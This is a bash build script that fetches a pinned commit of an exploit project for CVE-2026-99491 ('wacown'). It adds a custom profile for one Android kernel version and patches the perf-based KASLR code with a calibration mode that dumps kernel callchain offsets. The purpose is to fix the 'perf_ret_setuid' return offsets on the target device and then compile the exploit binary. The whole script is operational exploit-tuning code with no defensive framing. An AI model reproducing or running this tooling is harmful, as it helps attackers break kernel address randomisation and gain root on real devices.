#!/usr/bin/env bash
# Build wacown (R0rt1z2/CVE-2026-99491) with the hand-authored PGIM10 profile.
#
# Adds, on top of upstream @ UPSTREAM_SHA:
#   include/profiles/pgim10.h   our calibration for
#                               5.4.233-qgki-22709-g578111018ad8
#   src/profiles.c              registers the profile (searched first)
#   src/kaslr/perf.c            WACOWN_CALIB=1 dumps every perf sample and its
#                               callchain as offsets from the image base, so
#                               perf_ret_{setuid,wrapper}_off can be fixed with
#                               one run on the device.
#
# Usage:
#   NDK=/path/to/ndk ./build_wacown.sh           # out/wacown
#   OUT_DIR=/tmp/o ./build_wacown.sh
set -euo pipefail

UPSTREAM="https://github.com/R0rt1z2/CVE-2026-99491"
UPSTREAM_SHA="1aa404f134a5b4ed2f6113594e23fa15122edb53"

HERE="$(cd "$(dirname "$0")" && pwd)"
BUILD_DIR="${BUILD_DIR:-$HERE/build}"
OUT_DIR="${OUT_DIR:-$HERE/out}"
NDK="${NDK:-${ANDROID_NDK_LATEST_HOME:-${ANDROID_NDK_HOME:-}}}"
[ -n "$NDK" ] && [ -d "$NDK" ] || { echo "NDK not found (set NDK=...)" >&2; exit 1; }

mkdir -p "$BUILD_DIR" "$OUT_DIR"

SRC="$BUILD_DIR/upstream"
rm -rf "$SRC"
git init -q "$SRC"
git -C "$SRC" remote add origin "$UPSTREAM"
git -C "$SRC" fetch -q --depth 1 origin "$UPSTREAM_SHA"
git -C "$SRC" checkout -q FETCH_HEAD
echo "[build] upstream $(git -C "$SRC" rev-parse --short HEAD)"

cp "$HERE/pgim10.h" "$SRC/include/profiles/pgim10.h"

python3 - "$SRC" <<'PY'
import sys, pathlib

root = pathlib.Path(sys.argv[1])

# 1) register the profile group (searched before the built-in devices)
p = root / "src/profiles.c"
s = p.read_text()
s = s.replace('#include "profile.h"\n',
              '#include "profile.h"\n#include "profiles/pgim10.h"\n', 1)
s = s.replace('static const struct target_profile *const profile_groups[] = {\n',
              'static const struct target_profile *const profile_groups[] = {\n'
              '    pgim10_profiles,\n', 1)
s = s.replace('static const size_t profile_group_counts[] = {\n',
              'static const size_t profile_group_counts[] = {\n'
              '    sizeof(pgim10_profiles) / sizeof(pgim10_profiles[0]),\n', 1)
assert s.count("pgim10_profiles") == 3, s.count("pgim10_profiles")
p.write_text(s)

# 2) calibration dump for the two callchain return addresses
p = root / "src/kaslr/perf.c"
s = p.read_text()
s = s.replace("#include <stdint.h>\n", "#include <stdint.h>\n#include <stdlib.h>\n", 1)
anchor = "    uint64_t base = (ip & ~mask) - profile->kaslr_bucket_offset;\n"
assert anchor in s
calib = anchor + """    if (getenv("WACOWN_CALIB")) {
        uint64_t cbase = (ip & ~mask) - profile->kaslr_bucket_offset;
        LOGI("CALIB ip=%#llx off=%#llx reg=%#llx nr=%llu",
             (unsigned long long)ip, (unsigned long long)(ip - cbase),
             (unsigned long long)reg, (unsigned long long)nr);
        for (uint64_t ci = 0; ci < nr && ci < PERF_MAX_CALLCHAIN; ci++) {
            LOGI("CALIB cc[%llu]=%#llx off=%#llx", (unsigned long long)ci,
                 (unsigned long long)cc[ci],
                 (unsigned long long)(cc[ci] - cbase));
        }
    }
"""
s = s.replace(anchor, calib, 1)
p.write_text(s)
print("[build] patched profiles.c + perf.c")
PY

make -C "$SRC" NDK="$NDK" BUILD_DIR="$SRC/build" >/dev/null

cp "$SRC/build/wacown" "$OUT_DIR/wacown"
cp "$HERE/pgim10.h" "$OUT_DIR/pgim10.h"
sha256sum "$OUT_DIR/wacown" | tee "$OUT_DIR/wacown.sha256"
file "$OUT_DIR/wacown" || true
